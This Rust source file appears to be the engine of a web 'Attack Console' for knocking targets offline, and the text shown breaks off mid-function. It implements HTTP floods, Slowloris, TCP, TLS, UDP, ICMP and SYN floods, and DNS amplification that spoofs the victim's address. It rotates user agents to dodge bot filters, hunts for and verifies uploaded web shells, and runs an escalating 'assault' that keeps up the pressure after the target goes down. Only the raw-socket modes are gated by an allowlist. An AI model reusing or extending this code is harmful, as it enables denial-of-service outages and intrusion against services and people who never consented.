//! Multi-vector attack engine used by the Attack Console.
//!
//! Modes are grouped the same way the console exposes them:
//! - Layer 7: HTTP GET/POST flood and Slowloris.
//! - Layer 3/4: UDP, ICMP, TCP SYN and DNS amplification.
//! - Recon: non-destructive SQLi / traversal / exposed-file probing.
//!
//! Volumetric modes are deliberately capped (duration, workers, rate) so a
//! single backend process cannot accidentally flatten a target.

use crate::attack::{is_public_ip, validate_attack_url};
use reqwest::header::{ACCEPT, CACHE_CONTROL, CONTENT_TYPE, REFERER, USER_AGENT};
use reqwest::{Client, Url};
use serde::{Deserialize, Serialize};
use socket2::{Domain, Protocol, Socket, Type};
use std::collections::{BTreeMap, HashSet};
use std::net::{IpAddr, Ipv4Addr, SocketAddr, UdpSocket};
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};
use tokio::io::AsyncWriteExt;
use tokio::net::TcpStream;
use tokio::task::JoinSet;

const MIN_DURATION_MS: u64 = 1_000;
const MAX_DURATION_MS: u64 = 60_000;
const MAX_WORKERS: usize = 128;
const MAX_L4_WORKERS: usize = 16;
const DEFAULT_DURATION_MS: u64 = 8_000;
const DEFAULT_TIMEOUT_MS: u64 = 5_000;
const SLOWLORIS_KEEPALIVE_MS: u64 = 8_000;
const MAX_PAYLOAD_BYTES: usize = 60_000;
const MAX_ASSAULT_CYCLES: usize = 48;
const MAX_ASSAULT_BUDGET_MS: u64 = 540_000;
const DEFAULT_ASSAULT_BUDGET_MS: u64 = 300_000;
const RAW_SOCKET_ENABLED_ENV: &str = "JUTAK_ALLOW_RAW_SOCKET";
const RAW_SOCKET_ALLOWLIST_ENV: &str = "JUTAK_RAW_SOCKET_ALLOWLIST";

/// Raw-socket vectors (ICMP, SYN, DNS spoofing) are denied unless the operator
/// explicitly opts in *and* the target is listed in the allowlist. A boolean
/// alone must never enable spoofed traffic against arbitrary hosts.
#[derive(Debug, Clone, Default)]
struct RawSocketPolicy {
    enabled: bool,
    allowlist: Vec<String>,
}

impl RawSocketPolicy {
    fn from_env() -> Self {
        let enabled = std::env::var(RAW_SOCKET_ENABLED_ENV)
            .ok()
            .map(|raw| {
                matches!(
                    raw.trim().to_ascii_lowercase().as_str(),
                    "1" | "true" | "yes" | "on"
                )
            })
            .unwrap_or(false);

        let allowlist = std::env::var(RAW_SOCKET_ALLOWLIST_ENV)
            .unwrap_or_default()
            .split(',')
            .map(|entry| entry.trim().trim_end_matches('.').to_ascii_lowercase())
            .filter(|entry| !entry.is_empty())
            .collect();

        Self { enabled, allowlist }
    }

    fn allows(&self, host: &str, target_ip: IpAddr) -> bool {
        if !self.enabled || self.allowlist.is_empty() {
            return false;
        }

        let host = host.trim().trim_end_matches('.').to_ascii_lowercase();
        let target_ip = target_ip.to_string();
        self.allowlist.iter().any(|entry| {
            if let Some(suffix) = entry.strip_prefix("*.") {
                host == suffix || host.ends_with(&format!(".{suffix}"))
            } else {
                entry == &host || entry == &target_ip
            }
        })
    }
}

/// Rotated per request so simple bot filters and caches cannot pin one
/// fingerprint and serve a cached response for the whole flood.
const USER_AGENTS: &[&str] = &[
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_4) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:125.0) Gecko/20100101 Firefox/125.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148",
    "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Mobile Safari/537.36",
    "curl/8.7.1",
    "python-requests/2.31.0",
];

#[derive(Debug, Clone, Copy, PartialEq, Eq, Deserialize, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum AttackMode {
    HttpGetFlood,
    HttpPostFlood,
    Slowloris,
    TcpConnectFlood,
    TlsFlood,
    UdpFlood,
    IcmpFlood,
    SynFlood,
    DnsAmplification,
    Recon,
    ShellHunt,
}

impl AttackMode {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::HttpGetFlood => "http_get_flood",
            Self::HttpPostFlood => "http_post_flood",
            Self::Slowloris => "slowloris",
            Self::TcpConnectFlood => "tcp_connect_flood",
            Self::TlsFlood => "tls_flood",
            Self::UdpFlood => "udp_flood",
            Self::IcmpFlood => "icmp_flood",
            Self::SynFlood => "syn_flood",
            Self::DnsAmplification => "dns_amplification",
            Self::Recon => "recon",
            Self::ShellHunt => "shell_hunt",
        }
    }

    fn _is_layer4(self) -> bool {
        matches!(
            self,
            Self::UdpFlood
                | Self::IcmpFlood
                | Self::SynFlood
                | Self::DnsAmplification
                | Self::TcpConnectFlood
                | Self::TlsFlood
        )
    }
}

#[derive(Debug, Default, Clone, Deserialize)]
pub struct AttackOptions {
    /// Override the request path (layer 7) or TCP/UDP destination port.
    pub path: Option<String>,
    pub port: Option<u16>,
    pub payload_bytes: Option<usize>,
    /// UDP flood: spray datagrams across the whole port range.
    pub random_ports: Option<bool>,
    /// DNS amplification: list of open resolvers (host:port or host).
    pub resolvers: Option<Vec<String>>,
    /// DNS amplification query type (defaults to ANY / 255).
    pub qtype: Option<u16>,
    /// New connections to keep open for Slowloris (defaults to concurrency).
    pub connections: Option<usize>,
}

#[derive(Debug, Deserialize)]
pub struct AttackRunRequest {
    pub url: String,
    pub mode: AttackMode,
    pub duration_ms: Option<u64>,
    pub concurrency: Option<usize>,
    pub rate_limit: Option<u32>,
    pub timeout_ms: Option<u64>,
    #[serde(default)]
    pub options: AttackOptions,
}

#[derive(Debug, Serialize)]
pub struct AttackRunResponse {
    pub ok: bool,
    pub mode: String,
    pub url: String,
    pub target_ip: Option<String>,
    pub target_port: u16,
    pub duration_ms: u64,
    pub workers: usize,
    pub sent: u64,
    pub bytes_sent: u64,
    pub bytes_received: u64,
    pub errors: u64,
    pub rate_per_sec: f64,
    pub status_counts: BTreeMap<String, u64>,
    pub findings: Vec<ReconFinding>,
    /// Verified web-shell URLs (best effort upload + execution check).
    pub shells: Vec<String>,
    pub notes: Vec<String>,
    pub error: Option<String>,
}

/// One server-side assault session for a single link.
#[derive(Debug, Deserialize)]
pub struct AttackAssaultRequest {
    pub url: String,
    pub cycles: Option<usize>,
    pub stage_ms: Option<u64>,
    pub concurrency: Option<usize>,
    pub timeout_ms: Option<u64>,
    #[serde(default = "default_true")]
    pub include_raw: bool,
    #[serde(default = "default_true")]
    pub shell_hunt: bool,
    /// Keep hammering for this long after the target stops responding, so it
    /// does not bounce back the instant the barrage pauses.
    pub hold_ms: Option<u64>,
    /// Hard wall-clock budget for the whole assault (attack + probes + hold).
    pub budget_ms: Option<u64>,
}

#[derive(Debug, Clone, Serialize)]
pub struct AssaultStageFailure {
    pub stage: String,
    pub reason: String,
}

#[derive(Debug, Serialize)]
pub struct AttackAssaultResponse {
    pub ok: bool,
    pub url: String,
    /// down | alive | blocked | invalid | failed
    pub status: String,
    pub target_ip: Option<String>,
    pub target_port: u16,
    pub cycles_run: usize,
    pub cycles_requested: usize,
    pub vectors: usize,
    pub duration_ms: u64,
    pub sent: u64,
    pub bytes_sent: u64,
    pub bytes_received: u64,
    pub errors: u64,
    pub status_counts: BTreeMap<String, u64>,
    pub findings: Vec<ReconFinding>,
    pub shells: Vec<String>,
    pub stage_failures: Vec<AssaultStageFailure>,
    pub notes: Vec<String>,
    pub last_status: Option<u16>,
    pub last_error: Option<String>,
    pub error: Option<String>,
}

fn default_true() -> bool {
    true
}

#[derive(Debug, Clone, Serialize)]
pub struct ReconFinding {
    pub kind: String,
    pub severity: String,
    pub detail: String,
    pub url: Option<String>,
    pub status: Option<u16>,
}

#[derive(Default)]
struct Metrics {
    sent: AtomicU64,
    bytes_sent: AtomicU64,
    bytes_received: AtomicU64,
    errors: AtomicU64,
    status_counts: Mutex<BTreeMap<u16, u64>>,
}

impl Metrics {
    fn record_status(&self, status: u16) {
        let mut map = self.status_counts.lock().expect("status counter poisoned");
        *map.entry(status).or_insert(0) += 1;
    }

    fn status_map(&self) -> BTreeMap<String, u64> {
        self.status_counts
            .lock()
            .expect("status counter poisoned")
            .iter()
            .map(|(status, count)| (status.to_string(), *count))
            .collect()
    }
}

#[derive(Clone)]
pub struct FloodEngine {
    http: Client,
    raw_policy: RawSocketPolicy,
}

impl FloodEngine {
    pub fn new() -> Result<Self, reqwest::Error> {
        let http = Client::builder()
            .redirect(reqwest::redirect::Policy::limited(4))
            .user_agent("JutakAttackBot/2.0 (+https://imphnen.dev)")
            .connect_timeout(Duration::from_secs(6))
            .pool_max_idle_per_host(256)
            .pool_idle_timeout(Duration::from_secs(20))
            .build()?;
        Ok(Self {
            http,
            raw_policy: RawSocketPolicy::from_env(),
        })
    }

    fn raw_socket_denied_reason(&self, host: &str, target_ip: IpAddr) -> Option<String> {
        if !self.raw_policy.enabled {
            return Some(format!(
                "raw socket modes dinonaktifkan; set {RAW_SOCKET_ENABLED_ENV}=1 dan isi {RAW_SOCKET_ALLOWLIST_ENV} hanya untuk target berizin"
            ));
        }
        if self.raw_policy.allowlist.is_empty() {
            return Some(format!(
                "raw socket modes diblokir karena {RAW_SOCKET_ALLOWLIST_ENV} kosong"
            ));
        }
        if !self.raw_policy.allows(host, target_ip) {
            return Some(format!(
                "raw socket modes diblokir untuk {host} ({target_ip}); target tidak ada di {RAW_SOCKET_ALLOWLIST_ENV}"
            ));
        }
        None
    }

    pub async fn run(&self, req: AttackRunRequest) -> AttackRunResponse {
        let duration = Duration::from_millis(
            req.duration_ms
                .unwrap_or(DEFAULT_DURATION_MS)
                .clamp(MIN_DURATION_MS, MAX_DURATION_MS),
        );
        let timeout = Duration::from_millis(
            req.timeout_ms
                .unwrap_or(DEFAULT_TIMEOUT_MS)
                .clamp(500, 30_000),
        );
        let default_workers = match req.mode {
            AttackMode::Recon | AttackMode::ShellHunt => 1,
            AttackMode::Slowloris => 32,
            AttackMode::HttpGetFlood | AttackMode::HttpPostFlood | AttackMode::TlsFlood => 16,
            AttackMode::TcpConnectFlood => 48,
            _ => 4,
        };
        let workers = req
            .concurrency
            .unwrap_or(default_workers)
            .clamp(1, MAX_WORKERS);
        let rate = req.rate_limit.unwrap_or(0);
        let started_at = Instant::now();

        let raw_url = req.url.trim().to_string();
        let parsed = match validate_attack_url(&raw_url).await {
            Ok(url) => url,
            Err((kind, msg)) => {
                return failed(
                    &raw_url,
                    req.mode,
                    duration,
                    workers,
                    vec![msg],
                    Some(kind.to_string()),
                );
            }
        };

        let metrics = Arc::new(Metrics::default());
        let mut notes = Vec::new();
        let mut findings = Vec::new();
        let mut target_ip: Option<IpAddr> = None;
        let mut target_port = parsed.port_or_known_default().unwrap_or(443);

        match req.mode {
            AttackMode::HttpGetFlood | AttackMode::HttpPostFlood => {
                if let Some(ip) = resolve_single_ip(&parsed).await {
                    target_ip = Some(ip);
                }
                let result = self
                    .http_flood(
                        &parsed,
                        req.mode == AttackMode::HttpPostFlood,
                        req.options.path.as_deref(),
                        workers,
                        rate,
                        timeout,
                        duration,
                        metrics.clone(),
                    )
                    .await;
                if let Err(err) = result {
                    return failed(&raw_url, req.mode, duration, workers, vec![err], None);
                }
            }
            AttackMode::Slowloris => {
                let ip = match resolve_single_ip(&parsed).await {
                    Some(ip) => ip,
                    None => {
                        return failed(
                            &raw_url,
                            req.mode,
                            duration,
                            workers,
                            vec!["host did not resolve to a public address".into()],
                            Some("dns".into()),
                        );
                    }
                };
                target_ip = Some(ip);
                target_port = req
                    .options
                    .port
                    .unwrap_or_else(|| parsed.port_or_known_default().unwrap_or(80));
                let connections = req
                    .options
                    .connections
                    .unwrap_or(workers)
                    .clamp(1, MAX_WORKERS);
                let host = parsed.host_str().unwrap_or_default().to_string();
                let tls = parsed.scheme() == "https";
                let result = slowloris(
                    &host,
                    ip,
                    target_port,
                    tls,
                    req.options.path.as_deref().unwrap_or("/"),
                    connections,
                    duration,
                    timeout,
                    metrics.clone(),
                )
                .await;
                if let Err(err) = result {
                    return failed(&raw_url, req.mode, duration, workers, vec![err], None);
                }
                notes.push(format!(
                    "{connections} koneksi dibuka dan ditahan tanpa menutup header"
                ));
            }
            AttackMode::TcpConnectFlood => {
                let ip = match resolve_single_ip(&parsed).await {
                    Some(ip) => ip,
                    None => {
                        return failed(
                            &raw_url,
                            req.mode,
                            duration,
                            workers,
                            vec!["host did not resolve to a public address".into()],
                            Some("dns".into()),
                        );
                    }
                };
                target_ip = Some(ip);
                target_port = req
                    .options
                    .port
                    .unwrap_or_else(|| parsed.port_or_known_default().unwrap_or(80));
                let result = tcp_connect_flood(
                    ip,
                    target_port,
                    workers,
                    rate,
                    timeout,
                    duration,
                    metrics.clone(),
                )
                .await;
                if let Err(err) = result {
                    return failed(&raw_url, req.mode, duration, workers, vec![err], None);
                }
                notes.push(format!(
                    "{workers} worker membuka/menutup koneksi TCP ke {ip}:{target_port}"
                ));
            }
            AttackMode::TlsFlood => {
                let ip = match resolve_single_ip(&parsed).await {
                    Some(ip) => ip,
                    None => {
                        return failed(
                            &raw_url,
                            req.mode,
                            duration,
                            workers,
                            vec!["host did not resolve to a public address".into()],
                            Some("dns".into()),
                        );
                    }
                };
                target_ip = Some(ip);
                target_port = req
                    .options
                    .port
                    .unwrap_or_else(|| parsed.port_or_known_default().unwrap_or(443));
                let host = parsed.host_str().unwrap_or_default().to_string();
                let result = tls_flood(
                    &host,
                    ip,
                    target_port,
                    workers,
                    rate,
                    timeout,
                    duration,
                    metrics.clone(),
                )
                .await;
                if let Err(err) = result {
                    return failed(&raw_url, req.mode, duration, workers, vec![err], None);
                }
                notes.push(format!(
                    "{workers} worker menyelesaikan handshake TLS berulang ke {host}:{target_port}"
                ));
            }
            AttackMode::UdpFlood => {
                let ip = match resolve_single_ip(&parsed).await {
                    Some(ip) => ip,
                    None => {
                        return failed(
                            &raw_url,
                            req.mode,
                            duration,
                            workers,
                            vec!["host did not resolve to a public address".into()],
                            Some("dns".into()),
                        );
                    }
                };
                target_ip = Some(ip);
                target_port = req
                    .options
                    .port
                    .unwrap_or_else(|| parsed.port_or_known_default().unwrap_or(80));
                let payload = req
                    .options
                    .payload_bytes
                    .unwrap_or(1_200)
                    .clamp(8, MAX_PAYLOAD_BYTES);
                let random_ports = req.options.random_ports.unwrap_or(true);
                let workers = workers.min(MAX_L4_WORKERS);
                let mut handles = Vec::new();
                for worker in 0..workers {
                    let m = metrics.clone();
                    let target = SocketAddr::new(ip, target_port);
                    let handle = tokio::task::spawn_blocking(move || {
                        udp_flood(
                            target,
                            payload,
                            random_ports,
                            rate / workers.max(1) as u32,
                            duration,
                            worker as u64,
                            m,
                        )
                    });
                    handles.push(handle);
                }
                for handle in handles {
                    if let Ok(Err(err)) = handle.await
                        && !notes.contains(&err)
                    {
                        notes.push(err);
                    }
                }
                notes.push(format!(
                    "UDP payload {payload} byte ke {} port {}",
                    target_ip.map(|ip| ip.to_string()).unwrap_or_default(),
                    if random_ports {
                        "acak".to_string()
                    } else {
                        target_port.to_string()
                    }
                ));
            }
            AttackMode::IcmpFlood => {
                let ip = match resolve_single_ip(&parsed).await {
                    Some(ip) => ip,
                    None => {
                        return failed(
                            &raw_url,
                            req.mode,
                            duration,
                            workers,
                            vec!["host did not resolve to a public address".into()],
                            Some("dns".into()),
                        );
                    }
                };
                if !is_public_ip(ip) {
                    return failed(
                        &raw_url,
                        req.mode,
                        duration,
                        workers,
                        vec![format!("{ip} is not a public address")],
                        Some("blocked_host".into()),
                    );
                }
                target_ip = Some(ip);
                let v4 = match ip {
                    IpAddr::V4(v4) => v4,
                    IpAddr::V6(_) => {
                        return failed(
                            &raw_url,
                            req.mode,
                            duration,
                            workers,
                            vec!["ICMP flood currently supports IPv4 only".into()],
                            None,
                        );
                    }
                };
                if let Some(err) =
                    self.raw_socket_denied_reason(parsed.host_str().unwrap_or_default(), ip)
                {
                    return failed(
                        &raw_url,
                        req.mode,
                        duration,
                        workers,
                        vec![err],
                        Some("raw_socket_blocked".into()),
                    );
                }
                if let Err(err) = check_raw_socket(Protocol::ICMPV4, "icmp") {
                    return failed(
                        &raw_url,
                        req.mode,
                        duration,
                        workers,
                        vec![err],
                        Some("permission".into()),
                    );
                }
                let payload = req
                    .options
                    .payload_bytes
                    .unwrap_or(56)
                    .clamp(8, MAX_PAYLOAD_BYTES);
                let workers = workers.min(4);
                let mut handles = Vec::new();
                for worker in 0..workers {
                    let m = metrics.clone();
                    let handle = tokio::task::spawn_blocking(move || {
                        icmp_flood(
                            v4,
                            payload,
                            rate / workers.max(1) as u32,
                            duration,
                            worker as u64,
                            m,
                        )
                    });
                    handles.push(handle);
                }
                for handle in handles {
                    match handle.await {
                        Ok(Err(err)) => {
                            if !notes.contains(&err) {
                                notes.push(err);
                            }
                        }
                        Ok(Ok(())) => {}
                        Err(err) => notes.push(format!("icmp worker crashed: {err}")),
                    }
                }
            }
            AttackMode::SynFlood => {
                let ip = match resolve_single_ip(&parsed).await {
                    Some(ip) => ip,
                    None => {
                        return failed(
                            &raw_url,
                            req.mode,
                            duration,
                            workers,
                            vec!["host did not resolve to a public address".into()],
                            Some("dns".into()),
                        );
                    }
                };
                let IpAddr::V4(target_v4) = ip else {
                    return failed(
                        &raw_url,
                        req.mode,
                        duration,
                        workers,
                        vec!["SYN flood currently supports IPv4 only".into()],
                        None,
                    );
                };
                target_ip = Some(ip);
                target_port = req
                    .options
                    .port
                    .unwrap_or_else(|| parsed.port_or_known_default().unwrap_or(80));
                if let Some(err) =
                    self.raw_socket_denied_reason(parsed.host_str().unwrap_or_default(), ip)
                {
                    return failed(
                        &raw_url,
                        req.mode,
                        duration,
                        workers,
                        vec![err],
                        Some("raw_socket_blocked".into()),
                    );
                }
                if let Err(err) = check_raw_socket(Protocol::TCP, "syn") {
                    return failed(
                        &raw_url,
                        req.mode,
                        duration,
                        workers,
                        vec![err],
                        Some("permission".into()),
                    );
                }
                let workers = workers.min(MAX_L4_WORKERS);
                let mut handles = Vec::new();
                for worker in 0..workers {
                    let m = metrics.clone();
                    let handle = tokio::task::spawn_blocking(move || {
                        syn_flood(
                            target_v4,
                            target_port,
                            rate / workers.max(1) as u32,
                            duration,
                            worker as u64,
                            m,
                        )
                    });
                    handles.push(handle);
                }
                for handle in handles {
                    match handle.await {
                        Ok(Err(err)) => {
                            if !notes.contains(&err) {
                                notes.push(err);
                            }
                        }
                        Ok(Ok(())) => {}
                        Err(err) => notes.push(format!("syn worker crashed: {err}")),
                    }
                }
                notes.push(format!(
                    "SYN tanpa ACK ke {target_v4}:{target_port} (half-open)"
                ));
            }
            AttackMode::DnsAmplification => {
                let ip = match resolve_single_ip(&parsed).await {
                    Some(ip) => ip,
                    None => {
                        return failed(
                            &raw_url,
                            req.mode,
                            duration,
                            workers,
                            vec!["host did not resolve to a public address".into()],
                            Some("dns".into()),
                        );
                    }
                };
                let IpAddr::V4(target_v4) = ip else {
                    return failed(
                        &raw_url,
                        req.mode,
                        duration,
                        workers,
                        vec!["DNS amplification currently supports IPv4 only".into()],
                        None,
                    );
                };
                target_ip = Some(ip);
                let domain = parsed.host_str().unwrap_or_default().to_string();
                if let Some(err) = self.raw_socket_denied_reason(&domain, ip) {
                    return failed(
                        &raw_url,
                        req.mode,
                        duration,
                        workers,
                        vec![err],
                        Some("raw_socket_blocked".into()),
                    );
                }
                let resolvers =
                    resolve_resolvers(req.options.resolvers.as_deref().unwrap_or(&[])).await;
                if resolvers.is_empty() {
                    return failed(
                        &raw_url,
                        req.mode,
                        duration,
                        workers,
                        vec!["no usable DNS resolver (IPv4) provided".into()],
                        None,
                    );
                }
                let qtype = req.options.qtype.unwrap_or(255);
                let workers = workers.min(MAX_L4_WORKERS);
                let mut handles = Vec::new();
                for worker in 0..workers {
                    let m = metrics.clone();
                    let domain = domain.clone();
                    let resolvers = resolvers.clone();
                    let handle = tokio::task::spawn_blocking(move || {
                        dns_amplification(
                            target_v4,
                            &domain,
                            &resolvers,
                            qtype,
                            rate / workers.max(1) as u32,
                            duration,
                            worker as u64,
                            m,
                        )
                    });
                    handles.push(handle);
                }
                for handle in handles {
                    match handle.await {
                        Ok(Err(err)) => {
                            if !notes.contains(&err) {
                                notes.push(err);
                            }
                        }
                        Ok(Ok(())) => {}
                        Err(err) => notes.push(format!("dns worker crashed: {err}")),
                    }
                }
                notes.push(format!(
                    "Query {} tipe {qtype} ke {} resolver, sumber di-spoof ke {target_v4}",
                    domain,
                    resolvers.len()
                ));
            }
            AttackMode::Recon => {
                target_ip = resolve_single_ip(&parsed).await;
                findings = self.recon(&parsed, timeout).await;
            }
            AttackMode::ShellHunt => {
                target_ip = resolve_single_ip(&parsed).await;
                findings = self.shell_hunt(&parsed, timeout).await;
                let verified = findings.iter().filter(|f| f.kind == "web_shell").count();
                notes.push(format!("{verified} shell terverifikasi dari probe upload"));
            }
        }

        let reported_duration = if req.mode == AttackMode::Recon {
            started_at.elapsed()
        } else {
            duration
        };
        let elapsed = reported_duration.as_secs_f64().max(0.001);
        let sent = metrics.sent.load(Ordering::Relaxed);
        let errors = metrics.errors.load(Ordering::Relaxed);
        let shells: Vec<String> = findings
            .iter()
            .filter(|finding| finding.kind == "web_shell")
            .filter_map(|finding| finding.url.clone())
            .collect();
        let ok = sent > 0 || !findings.is_empty();
        if sent == 0 && findings.is_empty() && errors == 0 && notes.is_empty() {
            notes.push("tidak ada paket terkirim (rate limit terlalu rendah?)".into());
        }

        AttackRunResponse {
            ok,
            mode: req.mode.as_str().to_string(),
            url: raw_url,
            target_ip: target_ip.map(|ip| ip.to_string()),
            target_port,
            duration_ms: reported_duration.as_millis() as u64,
            workers,
            sent,
            bytes_sent: metrics.bytes_sent.load(Ordering::Relaxed),
            bytes_received: metrics.bytes_received.load(Ordering::Relaxed),
            errors,
            rate_per_sec: (sent as f64 / elapsed * 10.0).round() / 10.0,
            status_counts: metrics.status_map(),
            findings,
            shells,
            notes,
            error: None,
        }
    }

    /// Run the whole per-link assault server-side: harvest shells, then apply
    /// every vector in escalating cycles, verify liveness twice, and keep the
    /// pressure on for a while after the target stops responding.
    ///
    /// The queue used to orchestrate this from the browser; doing it in the
    /// backend means background tabs, slow event loops, or an aborted fetch
    /// cannot accidentally soften the barrage.
    pub async fn assault(&self, req: AttackAssaultRequest) -> AttackAssaultResponse {
        let started_at = Instant::now();
        let raw_url = req.url.trim().to_string();
        let cycles_requested = req.cycles.unwrap_or(16).clamp(1, MAX_ASSAULT_CYCLES);
        let base_stage_ms = req.stage_ms.unwrap_or(3_000).clamp(1_000, 15_000);
        let base_concurrency = req.concurrency.unwrap_or(96).clamp(1, MAX_WORKERS);
        let timeout = Duration::from_millis(
            req.timeout_ms
                .unwrap_or(DEFAULT_TIMEOUT_MS)
                .clamp(500, 30_000),
        );
        let budget = Duration::from_millis(
            req.budget_ms
                .unwrap_or(DEFAULT_ASSAULT_BUDGET_MS)
                .clamp(30_000, MAX_ASSAULT_BUDGET_MS),
        );
        let hold = Duration::from_millis(req.hold_ms.unwrap_or(0).clamp(0, 30_000));
        let probe_timeout = timeout.clamp(Duration::from_millis(4_000), Duration::from_secs(15));
        let hunt_timeout = timeout.clamp(Duration::from_millis(1_500), Duration::from_secs(4));

        let parsed = match validate_attack_url(&raw_url).await {
            Ok(url) => url,
            Err((kind, msg)) => {
                return assault_failed(
                    &raw_url,
                    cycles_requested,
                    kind.to_string(),
                    msg,
                    started_at,
                );
            }
        };

        let https = parsed.scheme() == "https";
        let host = parsed.host_str().unwrap_or_default().to_string();
        let target_ip = resolve_single_ip(&parsed).await;
        let target_port = parsed
            .port_or_known_default()
            .unwrap_or(if https { 443 } else { 80 });
        let raw_policy_allowed =
            target_ip.is_some_and(|ip| self.raw_socket_denied_reason(&host, ip).is_none());
        let raw_capable = req.include_raw
            && raw_policy_allowed
            && check_raw_socket(Protocol::ICMPV4, "icmp").is_ok()
            && check_raw_socket(Protocol::TCP, "syn").is_ok()
            && check_raw_socket(Protocol::UDP, "dns").is_ok();
        let modes = assault_modes_for(req.include_raw, raw_capable, https);
        let mut notes = Vec::new();
        if req.include_raw && !raw_capable {
            let reason = match target_ip {
                Some(ip) => self.raw_socket_denied_reason(&host, ip),
                None => {
                    Some("target tidak punya IP publik; raw socket tidak bisa dipakai".to_string())
                }
            }
            .unwrap_or_else(|| "CAP_NET_RAW/root tidak tersedia untuk ICMP/SYN/DNS".to_string());
            notes.push(format!(
                "{reason}; vektor raw dilewati, vektor L4/L7 non-raw tetap berjalan"
            ));
        }
        let mut findings = Vec::new();
        let mut stage_failures = Vec::new();
        let mut status_counts: BTreeMap<String, u64> = BTreeMap::new();
        let mut sent = 0u64;
        let mut bytes_sent = 0u64;
        let mut bytes_received = 0u64;
        let mut errors = 0u64;
        let mut cycles_run = 0usize;
        let mut last_status = None;
        let mut last_error = None;
        let mut target_down = false;
        let mut blocked = false;

        if req.shell_hunt {
            notes.push("shell hunt: memeriksa form/endpoint upload sebelum target dihantam".into());
            let hunt = self.shell_hunt(&parsed, hunt_timeout).await;
            findings.extend(hunt);
        }

        for cycle in 1..=cycles_requested {
            let elapsed = started_at.elapsed();
            if elapsed >= budget {
                notes.push(format!(
                    "budget {}ms habis sebelum siklus {cycle}",
                    budget.as_millis()
                ));
                break;
            }
            let remaining = budget - elapsed;
            if remaining < Duration::from_millis(1_000) {
                notes.push("sisa budget kurang dari satu siklus; berhenti".into());
                break;
            }

            // Escalate both duration and worker count each cycle so a stubborn
            // target never receives the exact same burst twice.
            let escalation = (1.0 + (cycle - 1) as f64 * 0.28).min(1.8);
            let stage_ms = ((base_stage_ms as f64 * escalation) as u64)
                .clamp(1_000, 15_000)
                .min(remaining.as_millis() as u64);
            let concurrency =
                ((base_concurrency as f64 * escalation) as usize).clamp(1, MAX_WORKERS);

            let (batch, failures) = self
                .run_vector_batch(&parsed, &modes, stage_ms, concurrency, timeout)
                .await;
            cycles_run = cycle;
            stage_failures.extend(failures);
            accumulate_batch_results(
                batch,
                &mut sent,
                &mut bytes_sent,
                &mut bytes_received,
                &mut errors,
                &mut status_counts,
                &mut stage_failures,
            );

            let probe = self.probe_assault(&parsed, probe_timeout).await;
            last_status = probe.status;
            last_error = probe.error.clone();
            if probe.down {
                tokio::time::sleep(Duration::from_millis(900)).await;
                let confirm = self.probe_assault(&parsed, probe_timeout).await;
                last_status = confirm.status;
                last_error = confirm.error.clone();
                target_down = confirm.down;
                blocked = confirm.blocked;
            } else {
                target_down = false;
                blocked = probe.blocked;
            }

            if target_down {
                notes.push(format!("target berhenti merespons setelah siklus {cycle}"));
                if hold.is_zero() {
                    break;
                }
                let hold_ms = (hold.as_millis() as u64)
                    .min(budget.saturating_sub(started_at.elapsed()).as_millis() as u64);
                if hold_ms < 1_000 {
                    break;
                }
                let hold_modes = assault_hold_modes(https);
                let (batch, failures) = self
                    .run_vector_batch(&parsed, &hold_modes, hold_ms, base_concurrency, timeout)
                    .await;
                stage_failures.extend(failures);
                accumulate_batch_results(
                    batch,
                    &mut sent,
                    &mut bytes_sent,
                    &mut bytes_received,
                    &mut errors,
                    &mut status_counts,
                    &mut stage_failures,
                );

                let hold_probe = self.probe_assault(&parsed, probe_timeout).await;
                last_status = hold_probe.status;
                last_error = hold_probe.error.clone();
                if hold_probe.down {
                    tokio::time::sleep(Duration::from_millis(900)).await;
                    let confirm = self.probe_assault(&parsed, probe_timeout).await;
                    last_status = confirm.status;
                    last_error = confirm.error.clone();
                    target_down = confirm.down;
                } else {
                    target_down = false;
                }
                if target_down {
                    notes.push(format!(
                        "target tetap lumpuh setelah fase tahan {}ms",
                        hold_ms
                    ));
                    break;
                }
                notes.push("target pulih saat fase tahan; serangan dilanjutkan".into());
            }

            if blocked {
                notes.push(format!(
                    "target membalas blokir (HTTP {}) pada siklus {cycle}",
                    last_status.unwrap_or(0)
                ));
                break;
            }
            if cycle < cycles_requested {
                notes.push(format!(
                    "siklus {cycle} selesai; target masih hidup, lanjut eskalasi"
                ));
            }
        }

        let shells: Vec<String> = findings
            .iter()
            .filter(|finding| finding.kind == "web_shell")
            .filter_map(|finding| finding.url.clone())
            .collect();
        if shells.is_empty() && req.shell_hunt {
            notes.push("belum ada web shell terverifikasi".into());
        } else if !shells.is_empty() {
            notes.push(format!("{} web shell terverifikasi", shells.len()));
        }

        let status = if target_down {
            "down"
        } else if blocked {
            "blocked"
        } else if sent == 0 && errors == 0 && findings.is_empty() {
            "failed"
        } else {
            "alive"
        };
        AttackAssaultResponse {
            ok: status != "failed",
            url: raw_url,
            status: status.to_string(),
            target_ip: target_ip.map(|ip| ip.to_string()),
            target_port,
            cycles_run,
            cycles_requested,
            vectors: modes.len(),
            duration_ms: started_at.elapsed().as_millis() as u64,
            sent,
            bytes_sent,
            bytes_received,
            errors,
            status_counts,
            findings,
            shells,
            stage_failures,
            notes,
            last_status,
            last_error,
            error: None,
        }
    }

    async fn run_vector_batch(
        &self,
        url: &Url,
        modes: &[AttackMode],
        duration_ms: u64,
        concurrency: usize,
        timeout: Duration,
    ) -> (Vec<AttackRunResponse>, Vec<AssaultStageFailure>) {
        let mut set = JoinSet::new();
        for mode in modes {
            let engine = self.clone();
            let url = url.to_string();
            let mode = *mode;
            let options = assault_options(mode, concurrency);
            set.spawn(async move {
                let response = engine
                    .run(AttackRunRequest {
                        url,
                        mode,
                        duration_ms: Some(duration_ms),
                        concurrency: Some(concurrency),
                        rate_limit: None,
                        timeout_ms: Some(timeout.as_millis() as u64),
                        options,
                    })
                    .await;
                (mode.as_str().to_string(), response)
            });
        }

